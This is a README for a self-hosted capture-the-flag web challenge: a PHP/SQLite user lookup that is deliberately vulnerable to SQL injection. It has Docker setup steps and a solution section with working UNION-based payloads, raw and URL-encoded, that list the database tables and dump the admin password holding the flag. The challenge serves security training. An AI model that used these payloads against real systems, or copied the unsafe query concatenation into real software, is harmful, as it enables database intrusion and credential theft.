# SQLite SQLi Challenge

Self-hostable web challenge that exposes a deliberately unsafe SQLite-backed user lookup service. The flag is stored as the admin password in a randomly named table that lives in `/tmp` inside the container.

## Layout
- `docker-compose.yml`: spins up a PHP 8.1 + Apache container and mounts `./web` into `/var/www/html`.
- `web/index.php`: renders the form and embeds the unsafe `LIKE "<query>"` filter.
- `web/config.php`: bootstraps a random `users_<number>` table, seeds `admin` (flag as password) and `guest`, and persists the table name in `/tmp`.

## Hosting locally
1) Prereqs: Docker and Docker Compose.
2) Build and start: `docker compose up --build -d`.
3) Browse: open `http://localhost:8080`.
4) Set a custom flag (default is `Securinets{z1d_enz3l_3aych_w3ld1}`) with:  
   `docker compose exec web sh -c 'echo "flag{your_flag_here}" > /flag'`
5) Reset with a new random table name by rebuilding: `docker compose down` then `docker compose up --build -d`.

## Solving (SQL injection)
The `query` GET parameter is concatenated directly into the SQL, so injecting a double quote closes the string and allows a union query.

1) Discover the random table name:  
   - Raw payload: `%" UNION SELECT name FROM sqlite_master WHERE type='table' -- `  
   - URL encoded example: `http://localhost:8080/?query=%25%22%20UNION%20SELECT%20name%20FROM%20sqlite_master%20WHERE%20type%3D'table'%20--%20`  
   The results show something like `users_4296026224`.
2) Dump the flag from the admin row (replace the table name):  
   - Raw payload: `%" UNION SELECT password FROM users_4296026224 WHERE username="admin" -- `  
   - URL encoded example: `http://localhost:8080/?query=%25%22%20UNION%20SELECT%20password%20FROM%20users_4296026224%20WHERE%20username%3D%22admin%22%20--%20`  
   The response prints the admin password, which is the flag.

That is all that is needed to both host the challenge locally and verify the solution path.
